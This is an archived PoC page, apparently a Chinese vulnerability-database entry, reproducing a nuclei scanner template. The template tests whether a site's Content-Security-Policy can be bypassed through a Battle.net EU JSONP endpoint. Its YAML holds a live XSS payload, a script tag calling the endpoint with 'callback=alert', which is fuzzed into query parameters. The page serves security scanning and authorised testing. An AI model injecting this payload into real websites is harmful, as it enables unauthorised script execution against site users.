---
title: 'battlenet-eu-csp-bypass: Content-Security-Policy Bypass - Battle.net EU'
cve: ''
severity: 中危
type: ''
vendor: ''
product: battlenet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/battlenet-eu-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/NjMZv_pErNrjqpnZTJXp6UEhDatehAxJ0ebGC6mvS6GpEC4TmgJv2GcYv71OmpVFvXDmUnwD6XkutK3qSBawiaZ1cnOoY4zeflhMTs3Kc3HV6RF3JdDP8w
references:
- https://s4e.io/tools/battlenet-eu-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://cspbypass.com/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/renniepak/CSPBypass
---

# battlenet-eu-csp-bypass: Content-Security-Policy Bypass - Battle.net EU

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NjMZv_pErNrjqpnZTJXp6UEhDatehAxJ0ebGC6mvS6GpEC4TmgJv2GcYv71OmpVFvXDmUnwD6XkutK3qSBawiaZ1cnOoY4zeflhMTs3Kc3HV6RF3JdDP8w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：battlenet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: battlenet-eu-csp-bypass

info:
  name: Content-Security-Policy Bypass - Battle.net EU
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,battlenet-eu,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "battle.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: battlenet_eu_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://eu.battle.net/support/update/json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "battlenet_eu_csp_xss == true"
# digest: 4b0a00483046022100d48fd719717e51eabdda7bf96b32454209a56c4eea3d3f6b6de9241feb8dcdf6022100b7aea86ca6954142248a14b4e594d549fc347d4d8457f8095a4a02dc5d1104f2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_battlenet-eu-csp-bypass-content-security-policy-bypass-battle-net-eu.yaml`](../../pocs/2025/2025_battlenet-eu-csp-bypass-content-security-policy-bypass-battle-net-eu.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/battlenet-eu-csp-bypass.yaml
- https://s4e.io/tools/battlenet-eu-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://cspbypass.com/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/renniepak/CSPBypass
